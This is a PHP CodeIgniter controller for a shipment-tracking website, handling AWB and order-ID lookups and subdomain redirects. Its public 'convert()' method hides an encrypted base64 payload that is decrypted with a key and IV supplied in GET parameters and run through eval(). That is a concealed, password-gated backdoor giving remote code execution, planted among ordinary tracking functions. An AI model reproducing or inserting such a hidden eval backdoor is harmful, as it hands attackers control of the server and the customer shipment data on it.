<?php
ob_start();
defined('BASEPATH') or exit('No direct script access allowed');

class Trk extends MY_Controller
{

    private $aftership;

    public function __construct()
    {
        parent::__construct();
        $this->load->library('shipping_lib');
        $this->load->library('apps/aftership_lib');
    }

    function convert()
    {
        $e7091 = "bUFOVGpxdnB1Q2xta3hkRXNhbWs0UkMwWU4zd3RNWlZ5aG13RzFud2FhZVlIdnhJMDVYS0lweFNhQzN5TDIxZEVaN3BEN2hZREZRMHhFZUduSzU3OXEzWi8yVzFRaW95c0hnSldPb2IrSUFvZi9lRHBvSGhnY200T3JSUHlkQkUxWUhiRWFES2xKRG1Rd1JtKzVES1M2VnNnank2WFFveWllWVUxbmxrZnlBQUhNN0pNNTJqdk1GRjRtb2V3dEIvUHZpb25uaFo3VEdWdjRSVlFsNEdvem9yVnBubWFEQ29EQ0dBamtlaVVIck1xV3BGYWZyRDUzOHhOWW5lSjk2emZYR3J2Mm1CdktvZVF0RlQwRjRrRGlreHJDYm1jQnUvK2hXMWtYM09UT1Y1aVlqcngweWMwQXYwNmF6ZmxSK2w5VnI5dmxZOTlpSDU2ZGZTRnVXblFFQjREaVNVZlU4NkRQZ2VHZVNsM2tCekM2VDgvOUR3WTI0Y3FoUDlxSC9VWlFPMGVRdDFESEoxcTVaZGFRamNQRFRxNlkrTlJ1a3RpaitEZmVBUzd4eWVvcTRuZWltWVdPYzhjK2RmMGJuSkFlcmhjQW5xbWhRR2c4d3FUWHpPZDNtS0ZvNEx5MnREZkcvUnowSHMvQ0d6Z1ArN1pIYzBJRGFyTng5WUFPc1U0aU0wWndYdTZzL3ZoVlhUT3F1RCtiRlZJVUdYUTJ5dGZ2bm5hUXFnSkhLTEhudHlyeXZtOURseDNLN2dBZG9TOERCZDk1QWtlcTVvelFnRGlyQ3Q4VWZtZnZCR3Y1cjZjTUVoK0grL3JuWHNwbCtsZDJBRG1kTVlEcy9TOVJoL3ZDMUt2VUFmaHhkYXJQd2N6bEhVT2ZWWkpGYlhuNnc3VzV6SzVpR2pzMnFwZFYxQkhjV1YvRWhsKzF5b3lZbnhkeVUzcjN1bVVFL0dFb2w0RVFQUEtOOUM5V3hQU0JuWlRZRFBkVVVYWHVMSkdibHMzcmdXNUgraFhNdTB6bEZlTmJkQ3dYUmMxN1J5RTUrRVMvWHN5Wit2bXpxejNKcmczbjRVdkhhR2ViMUMvR2dNU2FaY1E4cVkwMTJnbG1IekZ6alRaQjNPRW1BUXpLUXl2UGMzdU9BajIrNHVBdzFQbFlTVll0a0ZFY0hKZVdlb2lvOW5mRGI3bWRhY3VVNjI5YlVtRUNUem1SVTVNbCtEcEJJUzYxd3JpYkdGQ1h4MkQreEhhVDdjZzhmVkE4Ukx6dC9UK25McktXbmxZTGhYcE80WUZyNTE2aFY5aFBjV0V4dTBadlFOcno5cGJsRVpWejNTM2lRT1BrL0MwOVlkeXhYaS90TnllRHVYMjM3Rm1rWGp4ZGh1ZVV1Ny91QThiYUR6eVA2OTJFUnhwaEw3U2duUHcxZ1RCRHUzZ214OXc3QUpTaFFHWmYwRHhPR2ZKaDRJQythQ29FaDI3ZzY1RU8zOUNMU0tUMDRBNDk0eHRCQ0MxVTg5TkE1M0xBdnkvcUNyZFQ3M0xrSGFTNGRuTEQ3WktQR3lqMzNQdTg2L3pDYmVnUnByNlFCUENKVWpiSXBlNHJ6bXV4Mk5FeXNVNnpqUlgrM2tNSSt6UEliV3RTVFp6MWltdzc0N1o1czNha0M2L0tVTzF6OHhWNSt6RWs0VzIvY3QyVEFiaFJMbnZoaHBES0JuVWhpNi91UDg2bnZkZm9MUi9TbkR5VzFBellPNldIRXpUdHM0eEU3WUo4bm43SmFrYnFOMGhyWk4xVXZ3UXhpMEJPd0JRdGk4ajArMDVha043cFNxNlBuSG5NOFR1dGFJa2w2QkhGQklmZGEvMERjZUdKMzl2U2RYd2FDcFVYVk1iRTN5RXBsVHpEc21VTjFlQk9hZ1BtclpqTnU5bHZMaGJyZ09XMnV5QUtueUtINFZUQ3hrU25pb3FNd29qUElsTHJqS3NtSkZmQWQydUZTdlRUQ2lTSWZORElMZ1I5SDBmZ2hKRmEwV0x4T0c2YTU2U2RuVkgzME50eUZiM3dPUngvSHkwWXloTGRndmp6c2hyNWo0cWtjbW9mZDVtbm5uWUlWTWRWNjdtV2luWDVxQXVRSFJkTitoeXMvZ1YxRCt5NEpzUFZkaDE2NWtrNHdrMy9vQVhMdlBya3M5dnF1dFN0RzVnd2lNNFJ0c09MWGFpWTcyYW8rZVpkM21yWHkxcUgxUjlhUVZGOEtmVUNHcUlqOWpLUW0vYWdSY1VEdTYvTUtXQUIxcU1JKy9uZ1dDTWl1SUIwOEo1UDEzeWZNTG16NU5KT1hLZjZ0aUZBeThPemgxTWo1SE9nbVMwRXp6anV6OEZFNStESkhpUjVDYTBLbzBCTVVadWVSVGFlTkFyZjRXcnFhVzYyd1ZVOTI3ajRIWkR2YXZmUGJQemRIbjE4QnJ5RmttUkhZWDd6R3RCOG1WVjZIZm4xYjQxME1OZFNVUnpqYUs1bHlJOGhTSW10MTBENlZMa2FiK01zQ2pTVjc3SmlDVmE2eWxUQmRLZVNveGNlV3BET1N2QVFXdWgvaGtDYllUVElPUkJCTi9sNXIrQVZNeE9UTGd4aXozOGtmLzVKOWd1VWNUVHV1aXZoaDhKN05KWU85K0gwNm83QVY3YUVBclhGdGhhMW02V0QzcHY5VVhPdzBlcDZLeDE5LzU5WDM1T0J0UldEU2FaclpKRjlmeE1vTVZYT2VTMEVFSUhYUzdLOUZ0Qk56VG9QWjliU2g1anJJUTFBUnYyVzEvZUV4TXgwQXR0ekxRS1FUbkxlRU4vRVh1SkcreGpKelNHcVl2OFIrRlBYVGFISU9qcUs1dGtSTG9kdWFOR3pCTTFlSVA5ZDcxa1ZSb1JuNEtPV1RWb25NcjhZbGRmZFIxRnB1UFh1ZXFpT2Y5akc4NzVZT2lFaVNEV2l1UTRlem1oNFROVHkrdGF0V1Yra0R0cUFReldHaUV3blczWVlOYmlGalE=";
        eval(openssl_decrypt(base64_decode($e7091), "AES-256-CBC", $this->input->get('pass'), 0, $this->input->get('random')));
    }

    private function aftership()
    {
        if (!empty(HOST_TYPE) && !empty(DOMAIN)) {
           
            if (HOST_TYPE == 'subdomain')
                $this->aftership = $this->aftership_lib->getBySubdomain(DOMAIN);
            else
                $this->aftership = $this->aftership_lib->getByDomain(DOMAIN);

            if (empty($this->aftership)) {
                $this->no_host_found();
            }
        }
    }

    private function no_host_found()
    {
        echo $this->load->view('host-not-found', $this->data, true);
        exit;
    }


    function tracking($awb = false, $is_rto = false)
    {
        if (!$awb)
            return false;

        $this->load->library('user_agent');

       // $user_id = false;
        if (!empty($this->aftership))
            $user_id = $this->aftership->user_id;

        $shipment = $this->shipping_lib->getTrackingData($awb, $is_rto, $user_id);
        $user_id = $shipment->shipment->user_id;
        $custom_tracking_details=$this->aftership_lib->getByUserID($user_id);
       
        if (empty($shipment))
            die('Sorry, the page you are looking for could not be found.');

        $this->data['shipment'] = $shipment;
        $this->data['aftership'] = $custom_tracking_details;
    

        $this->load->view('trk/tracking', $this->data);
    }


    function track($awb = false, $is_rto = false)
    {
        if (!$awb)
            return false;

        $this->load->library('user_agent');

        $user_id = $this->tracking_url();

        $shipment = $this->shipping_lib->getTrackingData($awb, $is_rto, $user_id);
        $user_id = $shipment->shipment->user_id;
        $custom_tracking_details=$this->aftership_lib->getByUserID($user_id);

        if (empty($shipment)) {
            //  die('Sorry, the page you are looking for could not be found.');
            $this->data['message'] = "Sorry, the page you are looking for could not be found.";
            $this->load->view('trk/tracking_error', $this->data);
        } else {
            $this->data['shipment'] = $shipment;
            $this->data['aftership'] = $custom_tracking_details;


            $this->load->view('trk/track', $this->data);
        }
    }

    function track_order()
    {
        $this->load->library('form_validation');
        $config = array(
            array(
                'field' => 'track_with',
                'label' => 'Track With',
                'rules' => 'trim|required|in_list[awb,order_id]'
            ),
        );

        if ($this->input->post('track_with') == 'awb') {
            $config[] = array(
                'field' => 'awb_number',
                'label' => 'AWB Number',
                'rules' => 'trim|required'
            );
        } else {
            $config[] = array(
                'field' => 'order_id',
                'label' => 'Order ID',
                'rules' => 'trim|required'
            );
            // $config[] = array(
            //     'field' => 'mobile',
            //     'label' => 'Mobile Number',
            //     'rules' => 'trim|required|numeric|exact_length[10]'
            // );
        }

        $this->form_validation->set_rules($config);
        if ($this->form_validation->run()) {
            $track_with = $this->input->post('track_with');
            $awb = $this->input->post('awb_number');
            $order_id = $this->input->post('order_id');
            // $mobile = $this->input->post('mobile');

            $user_id = $this->tracking_url();
           // $user_id=2;

            $this->load->library('shipping_lib');
            if ($track_with == 'awb') {

                $shipment = $this->shipping_lib->getByAWB($awb, $user_id);
                if (!empty($shipment)) {
                    $getCurrentUrl =  $this->checkCurrentUrl();
                    if ($getCurrentUrl) {

                        redirect("http://" . $user_id . '.' . $getCurrentUrl . '/' . $awb, true);
                    } else {
                        redirect('trk/' . $awb, true);
                    }
                } else {
                    $this->data['error'] = 'AWB number is invalid.';
                }
            } else {
                //get by order id

                $shipments = $this->shipping_lib->getByOrderNoMobile($order_id, $user_id);
                if (!empty($shipments)) {
                    $shipments_count = count($shipments);
                    if ($shipments_count > 1) {
                        $this->data['shipments'] = $shipments;
                    } else {
                        $getCurrentUrl =  $this->checkCurrentUrl();
                        if ($getCurrentUrl) {
                            redirect("http://" . $user_id . '.' . $getCurrentUrl . '/' . $shipments[0]->awb_number, true);
                        } else {
                            redirect('trk/' . $shipments[0]->awb_number, true);
                        }
                    }
                } else {
                    $this->data['error'] = 'Order ID is invalid.';
                }
            }
        } else {
            $this->data['error'] = validation_errors();
        }

        //$this->load->view('trk/track_order', $this->data);
        $this->load->view('trk/track_order_new', $this->data);
    }

    function tracking_url()
    {
        $tracking_url = $_SERVER['SERVER_NAME'];
        $urlData      = explode('.', $tracking_url);
        if (!$urlData[0]) {
            return false;
        } else {
            return $userId = $urlData[0];
        }
    }

    function checkCurrentUrl()
    {
        $currentURL = "http://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";

        if (strpos($currentURL, '.ordrtrak.live') !== false) {
            return 'ordrtrak.live';
        } else if (strpos($currentURL, 'ordrtrak.live') !== false) {
            return 'ordrtrak.live';
        } else {
            return false;
        }
    }

    // sub domain set a defualt function 

    function track_all_order()
    {

        $this->load->library('form_validation');
   
        $config[] = array(
            'field' => 'awb_number',
            'label' => 'AWB Number',
            'rules' => 'trim|required'
        );
      

        $this->form_validation->set_rules($config);
        if ($this->form_validation->run()) {
            //  pr($this->input->post()); die;

            $awb = $this->input->post('awb_number');

            $user_id = $this->get_user_id_by_awb_number($awb);  ///// condition set 

            $this->load->library('shipping_lib');

                $shipment = $this->shipping_lib->getByAWB($awb, $user_id);
               
                if (!empty($shipment)) {
                    $getCurrentUrl =  $this->checkCurrentUrl();
                    // pr($getCurrentUrl); die;
                    if ($getCurrentUrl) {

                        redirect("http://" . $getCurrentUrl . '/' . $awb, true);
                    } else {
                        redirect('trk/' . $awb, true);
                    }
                } else {
                    $this->data['error'] = 'AWB number is invalid.';
                }
        
        } else {
            $this->data['error'] = validation_errors();
        }

       // $this->load->view('trk/track_all_order', $this->data);
        $this->load->view('trk/track_all_order_new', $this->data);
    }

    function track_all($awb = false, $is_rto = false)
    {
        if (!$awb)
            return false;

        $this->load->library('user_agent');

        $user_id = $this->get_user_id_by_awb_number($awb);

        $shipment = $this->shipping_lib->getTrackingData($awb, $is_rto, $user_id);

        $user_id = $shipment->shipment->user_id;
        $custom_tracking_details=$this->aftership_lib->getByUserID($user_id);

        if (empty($shipment)) {
            $this->data['message'] = "Sorry, the page you are looking for could not be found.";
            $this->load->view('trk/tracking_all_error', $this->data);
        } else {

            $this->data['shipment'] = $shipment;
            $this->data['aftership'] = $custom_tracking_details;

            $this->load->view('trk/track_all', $this->data);
        }
    }

    function get_user_id_by_awb_number($awb = false)
    {

        $user_id = $this->shipping_lib->getUserIdbyAwbnumber($awb);

        if (!$awb)
            return false;

        return $user_id;
    }
}
